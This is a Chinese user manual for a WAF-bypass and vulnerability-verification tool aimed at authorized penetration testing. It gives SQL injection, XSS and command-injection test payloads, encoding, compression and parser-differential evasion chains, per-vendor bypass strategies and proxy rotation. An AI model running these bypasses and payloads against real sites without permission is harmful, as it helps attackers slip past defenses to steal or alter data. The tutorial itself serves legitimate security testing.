# FuckWaf 详细使用教程

适用版本：`0.23.0`

## 1. 先明确工具定位

FuckWaf 是一个面向已授权安全测试的 WAF 绕过与后端验证工具。

它主要解决以下问题：

1. 从 Burp Suite 或 Yakit 取得真实 HTTP 请求。
2. 原样重放正常请求，建立响应基线。
3. 发送未变异危险 payload，确认 WAF 是否拦截。
4. 生成编码、参数位置、压缩、分块和解析器差异请求。
5. 找到可能穿过 WAF 的请求链。
6. 用 marker、true/false 差分或漏洞验证器确认后端是否真正执行。
7. 保存精确请求、响应、哈希和可重放证据。

它不是以下工具：

- 不是自动打穿所有 WAF 的万能工具。
- 不是未授权目标扫描器。
- 不是只看 HTTP 200 就宣称漏洞成功的工具。
- 命令行与本地 Web 工作台共享同一套探测、变异和证据逻辑。
- 不会自动扩大 Host 范围或枚举源站。

## 2. 安装和启动

### 最省事：直接运行交互向导

```powershell
cd FuckWaf
python .\fuckwaf_wizard.py
```

也可以使用：

```powershell
python -m fuckwaf wizard
```

向导每一步都会显示编号和说明，适合第一次使用。它会自动检测请求参数、生成 marker、拼出命令、执行请求并显示报告路径。

项目要求 Python 3.10+。

### 方式一：项目目录直接运行

```powershell
cd FuckWaf
python -m fuckwaf --version
python -m fuckwaf --help
```

### 方式二：安装为命令

```powershell
python -m pip install -e .
fuckwaf --version
```

后面示例统一使用：

```powershell
python -m fuckwaf
```

### 2.4 使用 Web 可视化工作台

启动：

```powershell
python -m fuckwaf dashboard
```

终端会输出带访问令牌的本地地址：

```text
READY url=http://127.0.0.1:63124/?token=... port=63124
```

工作台默认只监听回环地址并使用随机空闲端口，不会占用本机已有服务端口。

在页面中可以：

1. 选择 `URL`、`原始 HTTP` 或 `cURL`。
2. 点击搜索按钮解析参数。
3. 选择智能检测、指纹识别、变异扫描或直接发送。
4. 勾选授权确认并点击“启动”。
5. 实时查看每个请求、HTTP 状态、WAF 判定和响应正文。
6. 任务完成后查看结构化 JSON 和报告文件路径。

Payload 类型保持“自动规划”时，智能检测会先根据参数名和接口路径生成漏洞假设，再为每个假设执行专用 Oracle。控制请求被拦截时进入 WAF 绕过搜索，未被拦截时直接验证。

“实时事件”中的每条响应都可以点击；点击后会自动切换到“响应”页签。

### 2.5 准备一个测试请求

从 Burp、Yakit 或浏览器开发者工具取得一个已授权请求，保存为：

```text
request.http
```

或者保存 Copy as cURL 内容：

```text
request.curl
```

随后先运行本地语义分析：

```powershell
python -m fuckwaf inspect `
  --curl-file .\request.curl `
  --output .\runs\inspect
```

### 2.6 使用代理池

Web 工作台左侧“代理池”支持粘贴或导入 `.txt`：

```text
http://127.0.0.1:8080
http://user:password@proxy.example:8080
https://proxy.example:8443
socks5://127.0.0.1:1080
socks5://user:password@127.0.0.1:1080
```

点击“连通性检查”会测试代理端口是否可连接，点击“应用到测试”后，新任务会按轮询或随机方式选择代理。

命令行示例：

```powershell
python -m fuckwaf scan `
  --curl-file .\request.curl `
  --param id `
  --payload "' OR 1=1--" `
  --proxy-file .\proxies.txt `
  --proxy-mode round_robin `
  --authorized
```

`scan`、`send`、`fingerprint` 支持：

- `--proxy`：重复传入单个代理。
- `--proxy-file`：读取每行一个代理的文本文件。
- `--proxy-mode round_robin|random`：轮询或随机选择。

## 3. 最重要的基础概念

### 3.1 原始请求

原始请求是从 Burp/Yakit 保存的完整 HTTP 请求，包括：

- 请求方法和路径。
- Host。
- Cookie 和认证 Header。
- Content-Type。
- Content-Length。
- 请求正文。

示例：

```http
POST /product HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0
Cookie: session=...
Content-Type: application/x-www-form-urlencoded
Content-Length: 6

id=1
```

尽量保留原始请求，不要只提供 URL。很多 WAF 的判定结果会受到 Cookie、认证 Header、Content-Type 和正文格式影响。

### 3.2 基线

基线是正常请求的响应，例如：

```text
HTTP 200
id=1 name=Apple price=10
```

后面的变异请求会与该响应比较状态码、正文长度和相似度。

### 3.3 阳性对照

阳性对照是把危险 payload 原样发送：

```text
id=1 AND 1=1
```

如果 WAF 正常，一般会返回 `403`。这个响应用来证明 WAF 确实在拦截危险请求。

### 3.4 变异请求

变异请求保持 payload 语义不变，但改变传输或解析方式，例如：

- gzip 压缩正文。
- GET 参数迁移到 POST 正文。
- Chunked 分块。
- JSON 与 Form 切换。
- 同名参数放入两个容器。
- Multipart 重复字段。
- 多层 URL/HTML/Unicode 编码。

### 3.5 Marker

Marker 是后端执行成功后会出现在响应中的唯一字符串。

例如 SQL 注入：

```sql
1 UNION SELECT 4,'WAFLAB_PWN',99
```

正常记录中不存在 `WAFLAB_PWN`，如果响应出现它，就能证明注入结果真的进入响应。

命令注入示例：

```text
& echo WAFLAB_CMD_OK &
```

响应出现 `WAFLAB_CMD_OK` 才能证明命令执行，而不是 WAF 单纯放行。

### 3.6 本地预检

`preflight` 不联网，只检查：

- 计划 JSON 是否有效。
- 请求文件是否存在、能否解析。
- 参数是否存在于指定位置。
- 策略是否适用于当前请求。
- 预估最少和最多请求数。

正式发送前建议先运行：

```powershell
python -m fuckwaf preflight `
  --plan .\campaign-plan.json `
  --output .\runs\preflight
```

## 4. 第一次测试：十分钟流程

### 第 1 步：从 Burp/Yakit 保存请求

在 Burp Proxy/HTTP History 或 Yakit HTTP History 中选中一个已授权请求，将原始请求保存为：

```text
request.http
```

确认文件包含请求头和空行后的正文。

如果不想手动整理原始请求，也可以在浏览器开发者工具、Burp 或 Yakit 中选择
“Copy as cURL”，保存为 `request.curl`，然后直接使用：

```powershell
--curl-file .\request.curl
```

也可以直接粘贴一行 cURL：

```powershell
--curl "curl 'https://example.com/search?q=hello' -H 'Cookie: session=...'"
```

当前支持常见的 `-X`、`-H`、`-d`、`--data-raw`、`--data-binary`、
`--json`、`-F`、`-b`、`-A`、`-u`、`--get` 和 Burp 风格的
`$'...'` 参数。

### 第 2 步：识别 WAF

```powershell
python -m fuckwaf fingerprint `
  --curl-file .\request.curl `
  --scheme https `
  --authorized
```

输出会给出：

- 响应状态。
- 是否命中 WAF 拦截特征。
- 建议使用的 WAF 策略。
- WAF 指纹。

如果已经明确是雷池：

```powershell
--waf safeline
```

### 第 3 步：扫描绕过候选

```powershell
python -m fuckwaf scan `
  --request .\request.http `
  --param id `
  --payload "1 UNION SELECT 4,'WAFLAB_PWN',99" `
  --profile balanced `
  --waf auto `
  --authorized `
  --emit-raw-requests
```

检查输出中的：

- 基线状态。
- 阳性对照是否被拦截。
- `BYPASS_CANDIDATE`。
- `requests/*.http`。

### 第 4 步：用真实 payload 直接发送

```powershell
python -m fuckwaf send `
  --request .\request.http `
  --param id `
  --payload "1 UNION SELECT 4,'WAFLAB_PWN',99" `
  --waf safeline `
  --expect-marker WAFLAB_PWN `
  --output .\runs\send-sqli `
  --authorized
```

只有响应中出现 `WAFLAB_PWN`，才标记为 `VERIFIED`。

### 第 5 步：查看证据

```text
runs/send-sqli/
├── send-report.md
├── send-report.json
├── request-control.http
├── response-control.http
├── request-attack.http
├── response-attack.http
└── attempts/
```

将 `request-attack.http` 放回 Burp Repeater 或 Yakit，可以逐字节复现。

## 5. 参数位置

使用 `--location` 明确参数位置：

| 位置 | 示例请求 |
|---|---|
| `query` | `GET /search?q=hello` |
| `form` | `Content-Type: application/x-www-form-urlencoded` |
| `json` | `{"id":"1"}` |
| `cookie` | `Cookie: probe=hello` |
| `header` | `X-Test: hello` |
| `raw` | XML、GraphQL、Multipart 等原始正文 |

省略 `--location` 时，工具会尝试自动识别。

如果参数是 JSON 嵌套字段：

```json
{"filter":{"id":"1"}}
```

当前简单参数模式可能无法直接定位，建议把完整 payload 位置替换为占位符：

```json
{"filter":{"id":"PAYLOAD"}}
```

然后使用：

```powershell
--location raw --param PAYLOAD
```

## 6. 策略说明

### 6.1 传输层

| 策略 | 用途 |
|---|---|
| `gzip` | 压缩完整请求正文 |
| `deflate` | 使用 deflate 压缩正文 |
| `chunked-1` | 每 1 字节分块 |
| `chunked-2` | 每 2 字节分块 |
| `chunked-4` | 每 4 字节分块 |

### 6.2 方法转换

| 策略 | 用途 |
|---|---|
| `query-to-form` | GET Query 参数迁移到 POST Form |
| `query-to-json` | GET Query 参数迁移到 POST JSON |
| `query-to-form+gzip` | 方法转换后压缩正文 |
| `query-to-json+gzip` | JSON 转换后压缩正文 |

### 6.3 解析器差异

| 策略 | 用途 |
|---|---|
| `cross-body` | Query 保留安全值，攻击值放入 Form |
| `cross-query` | Form 保留安全值，攻击值放入 Query |
| `cross-location` | Query 和 Form 都放入攻击值 |
| `json-escaped-key` | 追加 Unicode 转义的同名 JSON key |
| `multipart-duplicate` | 同名 Multipart 字段先安全后攻击 |

### 6.4 输入窗口

| 策略 | 用途 |
|---|---|
| `prefix-1k` | payload 前添加 1KB 良性内容 |
| `prefix-4k` | payload 前添加 4KB 良性内容 |
| `prefix-8k` | payload 前添加 8KB 良性内容 |
| `prefix-4k+gzip` | 前置窗口变化叠加压缩 |

### 6.5 组合

使用 `+` 组合：

```text
gzip+header-case
query-to-form+gzip
prefix-4k+gzip
cross-body+gzip
json-escaped-key+gzip
```

## 7. 各命令详解

### 7.1 `fingerprint`

目标：识别 WAF 产品和拦截页面。

```powershell
python -m fuckwaf fingerprint `
  --request .\request.http `
  --scheme https `
  --authorized
```

只看正常响应、不发主动探测：

```powershell
python -m fuckwaf fingerprint `
  --request .\request.http `
  --scheme https `
  --passive `
  --authorized
```

### 7.2 `scan`

目标：批量尝试不同变异，输出绕过候选。

```powershell
python -m fuckwaf scan `
  --request .\request.http `
  --param id `
  --payload "' OR 1=1--" `
  --profile deep `
  --waf auto `
  --adaptive-rounds 2 `
  --authorized `
  --emit-raw-requests
```

关键选项：

| 选项 | 说明 |
|---|---|
| `--profile quick` | 快速、少请求 |
| `--profile balanced` | 默认平衡 |
| `--profile deep` | 覆盖更多编码和解析差异 |
| `--no-padding-variants` | 关闭窗口填充 |
| `--stop-after-blocks` | 连续拦截多少次后停止 |
| `--stop-on-confidence` | 达到置信度后提前停止 |
| `--http-version 2` | 使用 HTTP/2 |

### 7.3 `compare`

目标：使用同一绕过链发送 SQL true/false payload，比较响应差异。

```powershell
python -m fuckwaf compare `
  --request .\sqli-request.http `
  --param id `
  --true-payload "1 AND 1=1" `
  --false-payload "1 AND 1=2" `
  --profile deep `
  --waf safeline `
  --authorized `
  --emit-raw-requests
```

自动尝试多组 SQL 语义：

```powershell
python -m fuckwaf compare `
  --request .\sqli-request.http `
  --param id `
  --pair-set semantic `
  --profile quick `
  --waf ml `
  --authorized
```

测试更多 WAF 规避语义，例如注释穿插、`TRUE/FALSE`、`||`、`XOR`、
`LIKE` 和 `BETWEEN`：

```powershell
python -m fuckwaf compare `
  --request .\sqli-request.http `
  --param id `
  --pair-set waf-evasion `
  --profile deep `
  --waf safeline `
  --authorized `
  --emit-raw-requests
```

### 7.4 `verify`

目标：使用固定 marker 验证具体漏洞。

支持：

```text
xss
cmd
traversal
ssrf
ssti
xxe
graphql
upload
```

示例：

```powershell
python -m fuckwaf verify `
  --request .\request.http `
  --param q `
  --vuln xss `
  --waf auto `
  --profile deep `
  --authorized `
  --emit-raw-requests
```

XML、GraphQL 或 Multipart 原始正文：

```powershell
python -m fuckwaf verify `
  --request .\xxe-request.http `
  --location raw `
  --param PAYLOAD `
  --vuln xxe `
  --waf auto `
  --authorized
```

### 7.5 `send`

目标：已知有效链后，直接发送真实危险 payload。

```powershell
python -m fuckwaf send `
  --request .\request.http `
  --param id `
  --payload "1 UNION SELECT 4,'WAFLAB_PWN',99" `
  --strategy gzip+header-case `
  --waf safeline `
  --expect-marker WAFLAB_PWN `
  --authorized
```

让工具自动选择链路：

```powershell
python -m fuckwaf send `
  --request .\request.http `
  --param id `
  --payload "1 UNION SELECT 4,'WAFLAB_PWN',99" `
  --waf auto `
  --expect-marker WAFLAB_PWN `
  --authorized
```

### 7.6 `visibility`

目标：不直接发送危险 payload，先用良性 marker 找出 WAF 与后端解析差异。

```powershell
python -m fuckwaf visibility `
  --request .\request.http `
  --param id `
  --location form `
  --waf safeline `
  --output .\runs\visibility `
  --authorized
```

结果中重点看：

```text
PARSER_DIVERGENCE
```

它表示：

- WAF 没有拦截。
- 后端观察到了 marker。

这比单纯 HTTP 200 更有价值。确认解析差异后，再用相同策略发送真实 payload：

```powershell
python -m fuckwaf send `
  --request .\request.http `
  --param id `
  --payload "1 UNION SELECT 4,'WAFLAB_PWN',99" `
  --strategy gzip `
  --waf safeline `
  --expect-marker WAFLAB_PWN `
  --authorized
```

### 7.7 `evolve`

目标：从种子 payload 自动生成语法变体，根据 WAF 和后端反馈继续搜索。

```powershell
python -m fuckwaf evolve `
  --request .\request.http `
  --param user_name `
  --seed-payload "WAFLAB_EVOLVE' OR 1=1#" `
  --marker WAFLAB_EVOLVE `
  --visibility-report .\runs\visibility\visibility-report.json `
  --max-attempts 16 `
  --beam-width 4 `
  --strategy-limit 1 `
  --payload-type auto `
  --waf safeline `
  --output .\runs\evolve `
  --authorized
```

它会自动尝试：

- 关键字拆分：`O/**/R`
- MySQL 版本注释
- 大小写
- Tab/换行
- 空格替换为注释
- 括号表达式
- 十六进制等值
- `NOT`
- `LIKE`
- `BETWEEN`

每轮根据 WAF 是否拦截、响应状态、marker 位置和响应长度评分，再选择高分 payload 继续变异。

`--payload-type` 支持：

```text
auto
sqli
xss
cmd
traversal
ssti
generic
```

不同类型使用不同变异族。`--strategy-limit 1` 表示先优先深入 payload
语法，而不是一下子把同一 payload 发给七种传输策略。

### 7.8 `preflight`

目标：联网前检查 campaign 计划。

```powershell
python -m fuckwaf preflight `
  --plan .\campaign-plan.json `
  --output .\runs\preflight
```

输出：

```text
runs/preflight/
├── preflight.json
└── preflight.md
```

### 7.9 `campaign`

目标：批量执行多任务、重复验证、断点恢复。

```powershell
python -m fuckwaf campaign `
  --plan .\campaign-plan.json `
  --output .\runs\campaign `
  --authorized `
  --delay 0.2
```

恢复：

```powershell
python -m fuckwaf campaign `
  --plan .\campaign-plan.json `
  --output .\runs\campaign `
  --resume `
  --authorized
```

### 7.10 `window-scan`

目标：估算 ML/AI WAF 的正文检查窗口。

```powershell
python -m fuckwaf window-scan `
  --request .\request.http `
  --param id `
  --true-payload "1 AND 1=1" `
  --false-payload "1 AND 1=2" `
  --output .\runs\window `
  --authorized
```

### 7.11 `calibrate`

目标：记录 WAF 模型决策，检测规则或模型版本漂移。

```powershell
python -m fuckwaf calibrate `
  --request .\request.http `
  --param id `
  --true-payload "1 AND 1=1" `
  --false-payload "1 AND 1=2" `
  --baseline .\runs\previous\calibration.json `
  --output .\runs\current `
  --authorized
```

### 7.12 `origin-scan`

目标：只测试用户明确提供的源站候选。

```powershell
python -m fuckwaf origin-scan `
  --request .\request.http `
  --param id `
  --true-payload "1 AND 1=1" `
  --false-payload "1 AND 1=2" `
  --origin 203.0.113.10:443 `
  --output .\runs\origin `
  --authorized
```

工具不会自动枚举或猜测源站。

### 7.13 `inspect`

目标：本地理解请求语义，不联网。

```powershell
python -m fuckwaf inspect `
  --request .\request.http `
  --scheme https `
  --output .\runs\inspect
```

会识别：

- Query、Form、JSON、Multipart、Cookie 字段。
- CSRF、密码和认证字段。
- 重复参数和重复解析 Header。
- Content-Encoding、Chunked、代理 IP Header。
- 高价值测试参数候选。

### 7.14 `intelligence`

目标：融合 visibility、evolve 和 send 报告，输出根因与蓝队修复建议。

```powershell
python -m fuckwaf intelligence `
  --visibility .\runs\visibility\visibility-report.json `
  --evolution .\runs\evolve\evolution-report.json `
  --send .\runs\send\send-report.json `
  --output .\runs\intelligence
```

主要根因类别：

```text
TOKEN_NORMALIZATION_GAP
PARSER_VISIBILITY_MISMATCH
COMPRESSION_DECODE_MISMATCH
REFLECTION_NOT_EXECUTION
```

## 8. Campaign 计划完整格式

示例：

```json
{
  "defaults": {
    "scheme": "https",
    "waf": "auto",
    "strategy": "auto",
    "repeat": 3,
    "required_successes": 2,
    "timeout": 12.0,
    "http_version": "1.1",
    "insecure": false
  },
  "jobs": [
    {
      "name": "search-xss",
      "request": "request.http",
      "param": "q",
      "location": "query",
      "payload": "<svg/onload=alert('WAFLAB_CAMPAIGN')>",
      "expect_marker": "WAFLAB_CAMPAIGN",
      "waf": "safeline",
      "strategy": "auto",
      "repeat": 3,
      "required_successes": 2,
      "timeout": 15.0,
      "http_version": "1.1"
    }
  ]
}
```

字段说明：

| 字段 | 必填 | 说明 |
|---|---|---|
| `name` | 否 | 任务名，默认自动生成 |
| `request` | 是 | 原始请求路径，可相对计划文件 |
| `scheme` | 否 | `http` 或 `https` |
| `param` | 是 | 目标参数名 |
| `location` | 否 | query/form/json/cookie/header/raw |
| `payload` | 是 | 真实危险 payload |
| `expect_marker` | 是 | 后端执行证明 |
| `waf` | 否 | safeline、ai、ml、auto 等 |
| `strategy` | 否 | `auto` 或指定链路 |
| `repeat` | 否 | 重复执行轮数 |
| `required_successes` | 否 | 判定稳定成功所需轮数 |
| `timeout` | 否 | 单请求超时 |
| `http_version` | 否 | `1.1` 或 `2` |
| `insecure` | 否 | 是否跳过 TLS 校验 |

## 9. 输出目录说明

### Scan

```text
runs/scan/
├── report.json
├── summary.md
├── attempts.jsonl
└── requests/
    └── *.http
```

### Compare

```text
runs/compare/
├── comparison.json
├── comparison.md
├── true/
│   ├── report.json
│   └── requests/
└── false/
    ├── report.json
    └── requests/
```

### Verify

```text
runs/verify/
├── verification.json
├── verification.md
├── 01-payload-name/
│   ├── report.json
│   └── requests/
```

### Send

```text
runs/send/
├── send-report.json
├── send-report.md
├── request-control.http
├── response-control.http
├── request-attack.http
├── response-attack.http
└── attempts/
```

### Campaign

```text
runs/campaign/
├── campaign-report.json
├── campaign-report.md
├── checkpoint.json
├── evidence-manifest.json
├── inputs/
│   ├── plan.json
│   └── requests/
└── jobs/
    └── 01-job/
        ├── job-report.json
        ├── job-report.md
        └── run-01/
            ├── send-report.json
            ├── send-report.md
            ├── request-attack.http
            └── response-attack.http
```

## 10. 结果怎么判断

### `BLOCKED`

仍然被 WAF 拦截。

### `WAF_BYPASS_ONLY`

请求穿过了 WAF，但没有证据证明后端执行了危险动作。

常见原因：

- 后端忽略了正文。
- Content-Encoding 不被后端支持。
- payload 被后端编码或过滤。
- 返回的是默认页面。

### `BYPASS_CANDIDATE`

请求没有被明显拦截，响应接近正常业务。

它仍然不是最终漏洞结论。

### `PASSED_UNCONFIRMED`

没有观察到拦截，但也没有后端执行证明。

### `VERIFIED`

固定 marker 出现在响应中，或 true/false 差分证明 SQL 语义被执行。

### `WAF 绕过 YES`

`send` 和 `campaign` 会单独报告 WAF 是否被绕过。它只表示请求没有被识别为
WAF 拦截，并不保证后端执行了 payload。

例如：

```text
WAF 绕过：YES
攻击请求：HTTP 302
后端结果：用户名或密码无效
登录绕过：未成功
```

`send` 还会报告 marker 出现的位置：

```text
body
header
cookie
```

只有 marker 出现在 2xx 响应正文中才满足当前的严格 `VERIFIED` 条件。
Cookie/Header 中出现 marker，或 4xx 错误页反射 marker，只表示后端观察或
处理了输入，不代表漏洞执行成功。

因此报告中必须分开写：

- WAF 是否拦截。
- 后端是否收到请求。
- 漏洞是否真正执行。
- 登录或权限是否被绕过。

### Campaign 状态

| 状态 | 含义 |
|---|---|
| `VERIFIED_STABLE` | 成功轮次达到要求 |
| `VERIFIED_UNSTABLE` | 至少成功一次，但稳定性不足 |
| `NOT_VERIFIED` | 没有观察成功后端 marker |
| `ERROR` | 网络、输入或运行错误 |

## 11. 常见漏洞的测试方法

### SQL 注入，可回显

```powershell
python -m fuckwaf send `
  --request .\request.http `
  --param id `
  --payload "1 UNION SELECT 4,'WAFLAB_PWN',99" `
  --waf auto `
  --expect-marker WAFLAB_PWN `
  --authorized
```

### SQL 注入，布尔差分

```powershell
python -m fuckwaf compare `
  --request .\request.http `
  --param id `
  --pair-set semantic `
  --waf auto `
  --authorized
```

### 反射型 XSS

```powershell
python -m fuckwaf verify `
  --request .\request.http `
  --param q `
  --vuln xss `
  --waf auto `
  --authorized `
  --emit-raw-requests
```

### 命令注入

```powershell
python -m fuckwaf verify `
  --request .\request.http `
  --param cmd `
  --vuln cmd `
  --waf auto `
  --authorized
```

### 路径穿越

```powershell
python -m fuckwaf verify `
  --request .\request.http `
  --param name `
  --vuln traversal `
  --waf auto `
  --authorized
```

### SSRF

```powershell
python -m fuckwaf verify `
  --request .\request.http `
  --param url `
  --vuln ssrf `
  --waf auto `
  --authorized
```

### SSTI

```powershell
python -m fuckwaf verify `
  --request .\request.http `
  --param tpl `
  --vuln ssti `
  --waf auto `
  --authorized
```

### XXE

```powershell
python -m fuckwaf verify `
  --request .\xxe-request.http `
  --location raw `
  --param PAYLOAD `
  --vuln xxe `
  --waf auto `
  --authorized
```

### GraphQL

```powershell
python -m fuckwaf verify `
  --request .\graphql-request.http `
  --location raw `
  --param PAYLOAD `
  --vuln graphql `
  --waf auto `
  --authorized
```

### 文件上传

```powershell
python -m fuckwaf verify `
  --request .\upload-request.http `
  --location raw `
  --param PAYLOAD `
  --vuln upload `
  --waf auto `
  --authorized
```

## 12. WAF 类型策略

### 长亭雷池 SafeLine

```powershell
--waf safeline
```

优先链路：

```text
gzip
gzip+header-case
query-to-form+gzip
query-to-json+gzip
```

### AI / LLM WAF

```powershell
--waf ai
```

常用：

```text
prefix-8k
prefix-16k
prefix-8k+gzip
query-to-form+prefix-8k+gzip
```

### 轻量 ML / ONNX WAF

```powershell
--waf ml
```

常用：

```text
prefix-1k
prefix-4k
prefix-8k
query-to-form+prefix-4k
```

### 不确定厂商

```powershell
--waf auto
```

## 13. 专业测试建议

1. 先 `preflight`，再 `campaign`。
2. 每个正式任务至少重复 3 次，要求至少 2 次成功。
3. 所有危险请求必须使用唯一 marker。
4. 保留未变异控制请求和响应。
5. 保留完整原始请求，不只保留 URL。
6. 不要只看 HTTP 200。
7. 报告里写清楚 WAF 版本、入口、协议、策略和请求文件哈希。
8. 请求间隔根据目标承受能力设置，不能无限加速。
9. 遇到 `429`、`503`、人机验证时立即降速或停止。
10. 每次 WAF 规则更新后重新执行 `calibrate` 和 campaign。

## 14. 常见问题

### 参数找不到

错误：

```text
parameter 'id' was not found; pass --location
```

解决：

```powershell
--param id --location form
```

或者确认参数实际是 `query`、`json`、`cookie`、`header` 或 `raw`。

### 请求超时

可能原因：

- WAF 对当前 IP 限速。
- 后端响应慢。
- HTTP/2 或 TLS 协商失败。

处理：

```powershell
--timeout 30 --delay 1
```

### 一直 403

说明：

- 当前策略未覆盖该 WAF。
- 请求 Header 或认证上下文不完整。
- 目标策略与实验环境不同。
- 已触发 IP 封禁或频率限制。

先降低频率，再重新 `fingerprint` 和 `preflight`。

### 返回 200，但没有 marker

这不是成功。常见原因：

- WAF 放行，但后端忽略正文。
- 编码链不被后端解码。
- payload 语法不符合后端。
- 返回默认业务页面。

### HTTP/2 返回失败

先确认服务端支持 ALPN `h2`：

```powershell
--http-version 2 --insecure
```

如果仍失败，改回 `--http-version 1.1`。

### Burp/Yakit 中重放失败

确认：

- 使用 `request-attack.http`，不是报告摘要。
- 保留 gzip 二进制正文。
- 保留原始 Host、Cookie 和认证 Header。
- Content-Length 与正文一致。

## 15. 退出码

| 退出码 | 含义 |
|---:|---|
| `0` | 执行完成，未确认成功 |
| `10` | 发现候选或验证成功 |
| `1` | 运行错误 |
| `2` | 未提供 `--authorized` 或参数错误 |

因此 `10` 不一定表示程序崩溃，而是工具刻意用非零退出码表示发现结果。

## 16. 最小命令速查

```powershell
# 版本
python -m fuckwaf --version

# 可视化工作台
python -m fuckwaf dashboard

# WAF 指纹
python -m fuckwaf fingerprint --request .\request.http --scheme https --authorized

# 扫描候选
python -m fuckwaf scan --request .\request.http --param id --payload "' OR 1=1--" --waf auto --authorized

# SQL 差分
python -m fuckwaf compare --request .\request.http --param id --pair-set semantic --waf auto --authorized

# XSS 验证
python -m fuckwaf verify --request .\request.http --param q --vuln xss --waf auto --authorized

# 直接发送
python -m fuckwaf send --request .\request.http --param id --payload "1 UNION SELECT 4,'WAFLAB_PWN',99" --waf auto --expect-marker WAFLAB_PWN --authorized

# 使用代理池
python -m fuckwaf scan --request .\request.http --param id --payload "' OR 1=1--" --proxy-file .\proxies.txt --authorized

# 计划预检
python -m fuckwaf preflight --plan .\campaign-plan.json --output .\runs\preflight

# 批量任务
python -m fuckwaf campaign --plan .\campaign-plan.json --output .\runs\campaign --authorized

# 断点恢复
python -m fuckwaf campaign --plan .\campaign-plan.json --output .\runs\campaign --resume --authorized
```

## 17. 授权边界

所有联网命令都需要 `--authorized`。

正式测试前必须确认：

- 目标在授权范围内。
- 允许执行漏洞验证 payload。
- 允许的请求频率和请求数量。
- 是否允许写入、上传或修改业务状态。
- 测试窗口和应急联系人。

只对明确授权的目标使用本工具。

